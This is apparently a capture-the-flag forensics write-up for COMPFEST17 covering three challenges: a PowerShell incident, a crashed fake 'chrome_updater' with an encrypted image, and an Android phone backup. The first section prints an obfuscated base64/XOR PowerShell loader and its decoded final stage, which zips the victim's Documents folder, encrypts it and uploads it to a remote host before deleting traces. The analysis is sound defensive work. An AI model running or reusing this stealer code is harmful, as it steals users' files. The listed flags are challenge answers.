c5Izw3OSMHPyk3BycpIAcnFzsFCSk3QjQHI14OBwkXNCkjOicpIBkkFzlZNCkjDgk5IAQ3Fz4aOCk3HicpI1UJKQlYNBc0BjcpIAAJFzsXOCkiJicpNwgjByMUJDkjGDcpNx83OQsVNDk3Kjc5IxU0OQ4HNzkiXTQHI108KQsGJykiVDsHID0nOT4ECSkgHT8pIBskFz8XDgcgWg45Iyc3ByRdNDkgRjQ5Izc3OTVZPCk3JScpIFknKT4UJCk3Ozc5IFg3ByBcNAcgBwkpIxgOBzgXDik3GCcpI0YJBzRcNCkjAgkXIAw3Fz0ANwc3ISc5N140ByYANzkiKzcpIwUOOSAVNBcgNTc5IiM3OTsHNykgBwkpIBUOOTwVNAcgPycpICEnOSBcNCkgWwk5IjsJBw5dOCkjGA45NwA3KT5cNCkjKgk5N1w0OScANxcgGD8pNygnFzgaJDk0FQkpN183OQtfDhcgHjQpIzUnKSIaJDkjXjcXNBs0BzVYNAcjHz85N1k3KTRYPCk3XCQpIBgnByRdDhcgDAkHNxU0BycaOCkgCCcpI1s0Fw4ANykiATQpIxgJKQlcNCk3AT8pNxckOSAaJAcgCScpI1Q3KSIVNAc3JzcXNBk0KSIaDjkjPAkHN0YkFw4aICkiFSApIAkjOSNZIDk0XyMHIxojOSReIDk3VScpIhwgOSEVIDk3CCcpIlsjKQlfIDkgJiM5NwckKTgUIDkiOiM5IAkjBz0AJwc3HSQ5NAIjKScaDikjWA4pIwQOOTpZNAcgBiQpIFgkKQxYNAcgXw45Ixc4FwgGJykgHycHIBwJKT1eDjkiAjQHND8jFzRcNDkjRg45NwM3FzhYNCkjPgk5Nzc3KQwANxcgKz85IjoJKSYHNykjDAk5NwQ3BydcNBc0XDQ5Ilk3BzkXOCkgByc5Nxg0KQ8ANzkiBjcpI1UJBwgXNDkgXD8HIBsJOSAANwcgWwkHICoJKTRcPCk3XiQpIF4kKQ5cNBcgGTQHIAgJBwkANwcjCT8pNygnOSQaJDk0XjQHNAo3ByNdNDkgPjcpIw83FwkXDjk3NTcHIwU3KTRdJCkgHycpNyI3FzVcNCkjIQk5Il88OSIGJzkjXzQHIykJOT0ANyk3Rjc5Iyc3FzkUOAc0FyA5IkIkFwgXDjkjBTQpIy8JKTdYDgcgOT8pIx00Fw5cNDk3PDc5Ijo3FyIUNCk3ADcHNyw3BzgXNCkjXiQXNCAnKTsFCSk3DzcHIwcJByQXNCkjVScpIgUnOSAXDjkjLzcpIzoJOTlYDgcgDj8XNCA3BzkHNzkgWzw5Ixk3BzVdDjkiGDQHIBkOBydeODk0AiM5NCkjFwgGOzkjCzcXNF80OQhYNAcjFDw5NwknKTcAPzkiXT85N1okOT8GNzkjXDcpIwQOFz8XDjkiAA4XIFw7KTQEOwc0WSA5IBQ3BzQGNykjCDcpIwUkOQgEJwcgFzQpIlU3OSFeNDkgHzQHIF43BzteNDkgFTQpIxQnOTUEJwc3XzcHIAYJOTtcNAc3GjQ5IAwJOSAaDikjWiQpN1sjKTsXDjkjXjQpIysJOTxYDgcgXT8pIwo3OT5cNDk3AjQ5IiQ3OSMUNCk3HzQHNx00OT4XNCkjGSQHNCcjFyZYJCkiHSQ5Ix00OTQXDgc3HzcpIAcJBw4XDjkiBjQpIwY8BzwBJxcgFQk5IBk3Fw8VNDk3NDcHIwE0BycVNCk3RjQpIzU3ByRdJAc0BCA5IlskFz9ZNCkjAQkXIyQ3OQgBNzkjXjcXNFQ/ByIBJxcgHwk5N1w0BycENxc0WDQ5IDc3Bw8BNwcjAzcpI1Q3BzpdJBc0ASQpIDsjFwkHJxcgBgk5Nz03OTQENxc0Djc5ICo3FzoBNwcjVDcpIxg0KSNdJCkiHScHNFk3FwkXNAc3HTQXNBU3OT8UPBc0CTc5ICc3FzkBNzkiHTcHIxo/Bz8GNwcgWw4HNwA3ByNfNBcgXw45N143BwwVNAcgRgkpIxs4FzcBJwcgIQkHNzw3OTpdDikgVA45IhwOKTwUDhcgAjQ5NwA0Bw5cNCkjBycpNyQjFyAUNCkiBDQXIx80Bz0VNAcgVDcXIxc0BwkVNCkjXicHNBkgKSZYJDk0AzcHNCk3BzVdNDkgAzcpIwI3OTwXDjk3ATcHI1s3FwldJCkiXCcXIAQOFyNcNCkjHQk5IiMJOQ4UPBc0LzcXNDg3KQ8VPCkjVDQ5IAI0OQtcNAcgBDs5NA4jBzsFIyk3ADg5I183FzsHNzkiNTcHIwg/KSYBJwc3Cj85Ihk8ByQBJyk3BTQ5Ix03KTtdDhcgOAk5IgIJKQsXOAc0ADgpNxsjFzsXDjk3XzcHNBc3KT0HNzkgATQ5N1s0BzRfNCkjKDcpIwAnFz4EIzkiOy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QpN1ogBz0FNwc0WzcpIx00Bz8VNCkjJTcXIAIJByEBNwcjGjQpI1skOTcEIzkiIycpNyIJFyIGOzkiWyQpIkY0FyRdDhcjLDc5NxU3KQxcNBc0Iz85NwckKSAUPDkgCz85IkY3KQxYNDkiPD85IjQ/KSBYPAcgIj8HIBo8OQsUPAcgCj8HIFo8KSEVPDkgAz85IDU/KQwVPDkgVT85IAE/OT4VPDkgGTw5IBw8BzoVPDkgOT85IFs8BzgVPDkgID8pIxgnOSQaJCk3PTc5IxUOKToGNzkiITcpIhUJOTkVNCk3GDwpNwQnOScaJCk3OjcHNzw3FzpdNDk3KTc5IAE0BzoUOCk3OicpI14JKTpcNBcjBjwpIh0nBzUEOwcgCz85ICk/FzlYNDkiODc5Ijw/BzhYPDkiJj8HIAM/OT8UPAcgKz8HICQ/FzQUPDkgND85IBk/OScVPDkgWjw5IFQ/ByEVPDkgHjw5IAc8KSAVPDkgWjw5IBg8KQkVPDkgBz85IAg/OTtdJAc0XwkpIl40BzUXNDkgKjc5IzU/KTUUDgc3HTcHIx0/KTkHCTkiJic5IwkjOSYVIDk3CSc5Nx8nKT8VICkiDicpIjcnKSABNzkiXzcHNxs0BzcFNyk3LicpNw4jOQ9ZNAc0Hjc5NFU0OT1fNBcgAwkpI1Q0BzQVNDkgKjcpIwUkByQEIxcjBCQ5NxcOOTkGCQc0Hw4pNyw7ByMEOyk3HiApN18kKT0EJwc3IDs5Ig4nFwxZJAcjWCc5Nxk4FzdcJCkjFSQXICQnKT4aPDkgGyQ5NAcOBw9YDikiFA4XI1oOByFfDjkjBQkpIwoJFyAXDgcgCwk5IAEJFyAaDgc3HTQ5Nxc3FzwGNxc0ADcHNDo3Bw4FNzkiBzQpIlk3OTVeNAcjDjc5I0Y0FzxdNBcgNTcHIBQ0OScVNDk0IDs5Igc7Bz9ZOBcjNDsHIz87BztcOCkjWTgXIEY4Bz0UODkgJDspIAU4KT0APzk3XjwpNx8/Fw8HPwc0OT85NAY8OSdYPCkiKT8XIyQ/KQtfPDkjAj8pI1s/FzgXPAcgJD85IDQ/OQlYICkiBSMXI1kjFwlfIDkjPyMpI14gFw4XIAcgFSA5IBojOSMaIBcjBiQpNyIjByQUPDkgHz85IkY0OThYNDkiHjw5Ijg/BwlYPAcgKj8HIBc8Fz4UPAcgPz8HIBo8Bz4VPDkgBD85IAk/KTQVPDkgJT85IAE8KQwVPDkgFD85IAA/ByYVPDkgLj85IF48OToVPDkgVD8pI14nFydUICUnSkpFCgMEHxk+WVsIHgwvAAIfK1dXMBkfCBsDAi5DAAgZHhQ+NkUKAwQfGT4ZCCpDVSs5OFdXMAoDBAkCDgMoQxkVCDlDAAgZHhQ+NkpWSR82QFxDQ0BFSR9DIQgDChkFRDBNQAcCBANNSkpNEU0ECBU=';$xd=[System.Convert]::FromBase64String($c);$rd='';foreach($b in $xd){$rd+=[char]($b -bxor $x)};iex $rd
```

The above code can be simplified to:

powershell

```powershell
1$x=109;$c='...';$xd=[System.Convert]::FromBase64String($c);$rd='';foreach($b in $xd){$rd+=[char]($b -bxor $x)};iex $rd
```

By changing the `iex` at the end to `Write-Host`, we can make the script output the decrypted result:

powershell

```powershell
1$x=109;$c='...';$xd=[System.Convert]::FromBase64String($c);$rd='';foreach($b in $xd){$rd+=[char]($b -bxor $x)};Write-Host $rd
```

Running it gives:

powershell

```powershell
1$r ='...' | iex
```

By removing the  `| iex` part layer by layer and re-running the script, we eventually deobfuscate it to the final layer:

powershell

```powershell
1$AAAAAAAAAAAAAABBBBBIIIiiAB='0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz!@#$%^&()_+-=[]{}~';$aadsfjkh=-join((1..15)|ForEach{$AAAAAAAAAAAAAABBBBBIIIiiAB[(Get-Random -Maximum $AAAAAAAAAAAAAABBBBBIIIiiAB.Length)]});$fnsdadkj="$env:TEMP\$aadsfjkh.zip";$cvmz="$env:TEMP\$aadsfjkh.enc";try{Get-ChildItem "$env:USERPROFILE\Documents" -Recurse -File|Where-Object{-not $_.PSIsContainer -and $_.Name -notlike "*transcript*" -and $_.Name -notlike "*.tmp"}|Compress-Archive -DestinationPath $fnsdadkj -CompressionLevel Fastest -ErrorAction SilentlyContinue;if(Test-Path $fnsdadkj){$pqoero=New-Object byte[] 16;$dma=New-Object byte[] 16;$zfsfdm=[System.Security.Cryptography.RNGCryptoServiceProvider]::Create();$zfsfdm.GetBytes($pqoero);$zfsfdm.GetBytes($dma);$zfsfdm.Dispose();$dmafnaas=[System.Security.Cryptography.Aes]::Create();$dmafnaas.Key=$pqoero;$dmafnaas.IV=$dma;$encryptor=$dmafnaas.CreateEncryptor();$dfnalkns=[System.IO.File]::ReadAllBytes($fnsdadkj);$agbaghb=$encryptor.TransformFinalBlock($dfnalkns,0,$dfnalkns.Length);$dmafnaas.Dispose();$combinedBytes=$pqoero+$agbaghb+$dma;[System.IO.File]::WriteAllBytes($cvmz,$combinedBytes);Remove-Item $fnsdadkj -Force -ErrorAction SilentlyContinue;iwr -Uri "http://192.168.18.76:8080/upload" -Method Post -InFile $cvmz -ContentType "application/octet-stream" -Headers @{"X-Filename"=(Split-Path $cvmz -Leaf)} -ErrorAction SilentlyContinue|Out-Null;if(Test-Path $cvmz){Remove-Item $cvmz -Force -ErrorAction SilentlyContinue}}}catch{}
```

The file transferred to `/upload` can be extracted from the traffic capture. This is the ciphertext.

We can write a Python script to recover this file:

1. Read the `.enc` file.
2. Split the file into three parts: the first 16 bytes are the Key, the last 16 bytes are the Initialization Vector (IV), and the middle part is the encrypted data.
3. Use the extracted Key and IV to perform AES decryption on the encrypted data.
4. Remove the padding from the end of the decrypted data.
5. Save the final plaintext data as a `.zip` file.

python

```python
1from Crypto.Cipher import AES
2from Crypto.Util.Padding import unpad
3import sys
4
5# --- Configuration ---
6encrypted_file_path = "upload"
7decrypted_zip_path = "decrypted.zip"
8# ---------------------
9
10def decrypt_file():
11    """Reads the .enc file, extracts Key/IV, decrypts, and saves the original .zip file."""
12
13    print(f"[*] Reading the encrypted file: '{encrypted_file_path}'")
14
15    with open(encrypted_file_path, "rb") as f:
16        full_data = f.read()
17
18    # Step 1: Extract the Key, IV, and Ciphertext from the file structure
19    key = full_data[:16]
20    iv = full_data[-16:]
21    ciphertext = full_data[16:-16]
22
23    print("[+] File components extracted successfully.")
24    print(f"    -> AES Key (HEX): {key.hex()}")
25    print(f"    -> AES IV (HEX):  {iv.hex()}")
26
27    try:
28        # Step 2: Create an AES cipher object in CBC mode
29        cipher = AES.new(key, AES.MODE_CBC, iv)
30
31        # Step 3: Decrypt the ciphertext and unpad it (PKCS7 padding is default)
32        decrypted_padded_data = cipher.decrypt(ciphertext)
33        original_data = unpad(decrypted_padded_data, AES.block_size)
34
35    except Exception as e:
36        print(f"\n[!] An unexpected error occurred during decryption: {e}")
37        sys.exit(1)
38
39    # Step 4: Save the decrypted bytes to a .zip file
40    with open(decrypted_zip_path, "wb") as f:
41        f.write(original_data)
42
43if __name__ == "__main__":
44    decrypt_file()
```

After decompressing the zip file, the flag is found inside a PDF file.

### FLAG

flag

```
🚩COMPFEST17{powershell_script_logging_is_very_powerfull_b4ffdc5da5}
```

## crash out

### Challenge

> Evan installed and executed a supposedly safe file. It caused his laptop to hang, several data to become corrupted, and new password-protected files to show up. The password popped up for a while, but I didn’t memorize it. Can you get me back my file?

### Solution

First, I mounted the image using FTK as the F drive.

I started by finding a genuinely encrypted zip file at `F:\Users\Evan\Documents\89a0b289f0221.zip`, but I couldn’t figure out the password.

Then, I located the file `F:\Users\Evan\Downloads\upload_queue\file.enc`. The strange thing about this file was that its header was that of a JPG, but it couldn’t be opened correctly after changing the extension to `.jpg`. This led me to suspect it was encrypted.

Next, I found a suspicious file: `F:\ProgramData\Dumps\chrome_updater.exe.34368.dmp`. Attempting to open it with WinDbg resulted in an error, so I resorted to analyzing the strings within it.

Searching for `89a0b289f0221.zip` or `file.enc` inside the dump led me to this line:

![COMPFEST17-1](./images/01.webp)

text

```
1C:\\Users\\Evan\\Documents\\89a0b289f0221.zip whereourcrashis --flag= --crash= null div raise --wait= --path= C:\\Users\\Evan\\Downloads\\upload_queue\\file.enc chrome_updater.exe
```

1. **chrome_updater.exe**: This is the executed program. Based on its name, it’s likely an updater for a Chromium-based application, which fits the challenge description of a “supposedly safe file”.
2. **—crash= null div raise**: This parameter explicitly instructs the program to perform an operation that will cause a crash.
   - null: Likely represents a **“null pointer dereference”**.
   - div: Likely represents a **“division-by-zero error”**.
   - raise: Likely represents **“throwing an exception”**.
3. **whereourcrashis**: This string is very colloquial, like a comment left by a developer. This ties into the theme of the challenge, not only confirming that this file is essential to the solution but also suggesting that the string itself will be very useful later.

I then tried to find `chrome_updater.exe` for reverse engineering but couldn’t locate it. However, during the search, I found a related Windows Error Reporting (WER) file: `F:\ProgramData\Microsoft\Windows\WER\ReportArchive\AppCrash_chrome_updater.e_7b71673944fedcfebbd880da83474929a7d18741_38b31a53_7dfb28da-126b-49f8-a06-216c4072ac0a\Report.wer`. It contained the following content:

text

```
1EventType=APPCRASH
2...
3Sig[6].Name=Exception Code
4Sig[6].Value=c0000005
5...
```

1. **EventType=APPCRASH:** The event type is an application crash.
2. **Sig[6].Name=Exception Code; Sig[6].Value=c0000005:** `c0000005` is the Windows exception code for an access violation. The most common cause of this exception is a **null pointer dereference**—that is, the program attempted to read from or write to a NULL memory address.

This matched my earlier speculation, confirming that `chrome_updater.exe`, `89a0b289f0221.zip`, and `file.enc` are highly relevant files for this challenge. The meaningful string `whereourcrashis` from the command line is also very likely related.

Connecting the dots—I couldn’t find the password for `89a0b289f0221.zip`, and the string `whereourcrashis` appeared right next to the zip file in the command—it was reasonable to infer that `whereourcrashis` was the password for `89a0b289f0221.zip`. Trying it confirmed this suspicion.

After decompressing `89a0b289f0221.zip`, I obtained a script for file encryption named `script.py`, with the following content:

python

```python
1import sys
2import hashlib
3import getpass
4
5HEADER_SIZE = 16
6def derive_key(password: str, length: int = 32) -> bytes:
7    return hashlib.sha256(password.encode()).digest()[:length]
8
9def transform(byte, key_byte, i):
10    xored = byte ^ key_byte
11    rotation = i % 3
12    return ((xored << rotation) | (xored >> (8 - rotation))) & 0xFF
13
14def encrypt(input_file, output_file, password):
15    key = derive_key(password)
16
17    with open(input_file, 'rb') as f:
18        data = f.read()
19
20    encrypted = bytearray(data[:HEADER_SIZE])
21
22    for i, byte in enumerate(data[HEADER_SIZE:], start=HEADER_SIZE):
23        key_byte = key[i % len(key)] ^ (i & 0x0F)
24        encrypted.append(transform(byte, key_byte, i))
25
26    with open(output_file, 'wb') as f:
27        f.write(encrypted)
28
29    print(f"Encrypted {input_file} -> {output_file}")
30
31if __name__ == "__main__":
32    if len(sys.argv) != 4:
33        print("Usage:")
34        print("python3 script.py encrypt input.jpg output.enc")
35        sys.exit(1)
36
37    mode, input_file, output_file = sys.argv[1:4]
38    password = getpass.getpass("Enter password: ")
39
40    if mode == "encrypt":
41        encrypt(input_file, output_file, password)
42    else:
43        print("Invalid")
```

I noticed the usage example was `python3 script.py encrypt input.jpg output.enc`. Considering the `file.enc` I had found, it was highly probable that it was encrypted by this very script. Therefore, I wrote a corresponding decryption script:

python

```python
1import sys
2import hashlib
3import getpass
4
5HEADER_SIZE = 16
6
7def derive_key(password: str, length: int = 32) -> bytes:
8    """与加密脚本完全相同的密钥派生函数。"""
9    return hashlib.sha256(password.encode()).digest()[:length]
10
11def untransform(byte, key_byte, i):
12    """
13    这是 transform 函数的逆函数。
14    1. 计算旋转位数。
15    2. 执行循环右移（ROR），这是循环左移（ROL）的逆操作。
16    3. 执行异或（XOR），这是其自身的逆操作。
17    """
18    rotation = i % 3
19    # 循环右移 (ROR)
20    rotated_byte = ((byte >> rotation) | (byte << (8 - rotation))) & 0xFF
21    # 异或 (XOR)
22    original_byte = rotated_byte ^ key_byte
23    return original_byte
24
25def decrypt(input_file, output_file, password):
26    key = derive_key(password)
27
28    with open(input_file, 'rb') as f:
29        data = f.read()
30
31    # 解密文件的前16字节头部是原文，直接复制
32    decrypted = bytearray(data[:HEADER_SIZE])
33
34    # 从第17个字节（索引16）开始循环解密
35    for i, byte in enumerate(data[HEADER_SIZE:], start=HEADER_SIZE):
36        # 1. 生成与加密时完全相同的 key_byte
37        key_byte = key[i % len(key)] ^ (i & 0x0F)
38
39        # 2. 调用逆向转换函数
40        decrypted_byte = untransform(byte, key_byte, i)
41        decrypted.append(decrypted_byte)
42
43    with open(output_file, 'wb') as f:
44        f.write(decrypted)
45
46    print(f"Decrypted {input_file} -> {output_file}")
47
48if __name__ == "__main__":
49    if len(sys.argv) != 4:
50        print("Usage:")
51        print("python3 script.py decrypt input.enc output.jpg")
52        sys.exit(1)
53
54    mode, input_file, output_file = sys.argv[1:4]
55    password = getpass.getpass("Enter password: ")
56
57    if mode == "decrypt":
58        decrypt(input_file, output_file, password)
59    else:
60        print("Invalid mode. Use 'decrypt'.")
```

Both encryption and decryption require a password. So far, the only password-like string I had encountered was `whereourcrashis`. I used it to decrypt `file.enc`, and as expected, it successfully decrypted into a JPG image.

There was only the image with no other information, so I suspected steganography. While checking the image’s EXIF information, I found a clue:

text

```
1Exif Image Width                : 1080
2Exif Image Height               : 1080
```

The EXIF information indicated the image dimensions were 1080x1080, but the actual size of the image was 1080x1024. This was clearly a case of JPG height/width steganography. After correcting the height, the flag was revealed at the bottom of the image.

### FLAG

flag

```
🚩COMPFEST17{cr4sh1ng_1nt0_th3_v0001d_b00m_boOm_B00M!!_b51a77934b}
```

## Mr & Mrs Smith

### Challenge

> A couple in our office has been rather suspicious these past few weeks, though I cant do much as the guy’s father hold an authorative position. A few days ago he asked me to help back up his phone, and I managed to keep several information just in case I find something to prove my suspicions. Hmm, what does he usually do with his phone?
>
> Chall: <https://drive.google.com/drive/folders/1mM3LckA_NZ5O-NskteQOE_8V-R7_g-Dk?usp=sharing>
>
> Zip password : 2a07b93ef0362ba7286d536ac1e16c17

### Solution

In the SQLite Files section, by sorting by modification date in descending order, we can see that only two files were modified in 2025: `bugle_db.db` on 2025-08-20, and `calendar.db` on 2025-08-12.

![COMPFEST17-2](./images/02.webp)

The `bugle_db.db` file stores the phone’s SMS messages. Let’s examine it for any useful information.

![COMPFEST17-3](./images/03.webp)

In the `message_text` table, the following conversation was found:

text

```
1Hey, did you finish documenting the warehouse issues?
2Yes, I have all the photos and safety violation reports ready
3Perfect. The board meeting is next week, we need to be ready
4I know. Dad's going to be furious but people could get seriously hurt
5The chemical storage violations alone could kill someone
6I uploaded everything to our secure drive
7Which one? We have multiple backup locations
8We upload our work here: https://drive.google.com/drive/folders/1wfF_RRAp_dyzDzHeNJhe4CvZNs9qbwUK?usp=sharing
9Great! What's the access code again?
10It's encrypted with the date of our first date-location, like 23122025-londonbridge
11Got it! The evidence package is solid. All papers, financial docs, everything. I'm pretty shocked to hear that you remember our anniversary.
12Yeah, I always keep a reminder of important dates and events on my phone. Anyways, I know this is hard with your family situation, but we're doing the right thing
13Agreed. I'll submit to the regulatory board next week
14Thanks for having my back on this. The safety violations are too serious to ignore
15Always. We have to protect the workers, even if it costs us our jobs
16The photos from the scanner app should be the final piece we need
17Perfect. See you at our usual spot later to go over the timeline?
18Yes. Same time as our anniversary dinner reservation 😉
19How was work today sweetie?
20Busy as usual. Lots of documentation work
21Don't work too hard! Remember family dinner Sunday
22Wouldn't miss it mom ❤️
23Thanks for dinner last night! Love you ❤️
24Poker night this Friday?
25Can't this week, working on a big project
26Everything OK? You've been busy lately
27Just some important stuff at work. Rain check?
28Game night tomorrow at 8?
29Safety inspection results are in
30When can we discuss them?
31Let's schedule something private
32Agreed. Too many ears in the office
33Meeting moved to 2 PM
34Want to grab lunch today?
35Can't today, buried in paperwork
36You've been stressed lately. Everything OK?
37Just work stuff. Nothing I can't handle
38Coffee later?
39The quarterly reports are due next week
40I'm working on the safety compliance section
41Make sure everything is thoroughly documented
42Project update needed ASAP
43Hey go and watch this https://youtu.be/eVpKuSGM_-E?si=SJn01Vi5Aw-bQJPm
44What's that
45Something important
46Package delivery attempted
47I wasn't expecting anything
48Your package has been delivered
49John, we need to discuss the safety audit results
50Of course. When would be convenient?
51Tomorrow morning, 8 AM sharp. Don't be late
52I'll be there sir
53And John... keep this between us for now
```

A Google Drive link is mentioned in the conversation: <https://drive.google.com/drive/folders/1wfF_RRAp_dyzDzHeNJhe4CvZNs9qbwUK?usp=sharing>

![COMPFEST17-4](./images/04.webp)

Inside this Google Drive folder, an encrypted file named `classified.pdf.gpg` was found.

From the conversation, we can also gather the following information:

The couple is not having an affair; they are actually whistleblowers. They are secretly collecting evidence of serious safety violations in the company’s warehouse and plan to submit it to the regulatory board next week to protect the workers. The man’s father is a high-ranking executive in the company, which adds significant pressure and risk to their investigation, explaining their need for secrecy.

`"Great! What's the access code again?" "It's encrypted with the date of our first date-location, like 23122025-londonbridge"` This exchange reveals the password format for the file in Google Drive: `DDMMYYYY-locationname`. The location format is all lowercase with no spaces (e.g., `londonbridge`). The next step is to find the date and location of their first date.

`"I'm pretty shocked to hear that you remember our anniversary." "Yeah, I always keep a reminder of important dates and events on my phone.` These two lines imply that the date of their first date is recorded on the phone. Following this lead, we’ll now examine `calendar.db`.

In record #16 of the `Event` table, we find an “Anniversary” event with the description `We started dating, and took a picture to commemorate it`. The `dtstart` timestamp is `1583193600000`, and the `eventTimezone` is `America/New_York`. Converting this timestamp gives us the date March 3, 2020. This provides the first part of the password: `03032020`.

![COMPFEST17-5](./images/05.webp)

Following the clue from the record, “took a picture to commemorate it,” we now look for the photo. By filtering the images for a modification date between March 2, 2020, and March 4, 2020, we find a single image:

![COMPFEST17-6](./images/06.webp)

Below is its EXIF information:

text

```
1...
2Software                        : Our first date
3Modify Date                     : 2020:03:03 14:30:00
4Date/Time Original              : 2020:03:03 14:30:00
5Create Date                     : 2020:03:03 14:30:00
6...
7GPS Latitude                    : 40 deg 47' 6.32" N
8GPS Longitude                   : 73 deg 58' 5.82" W
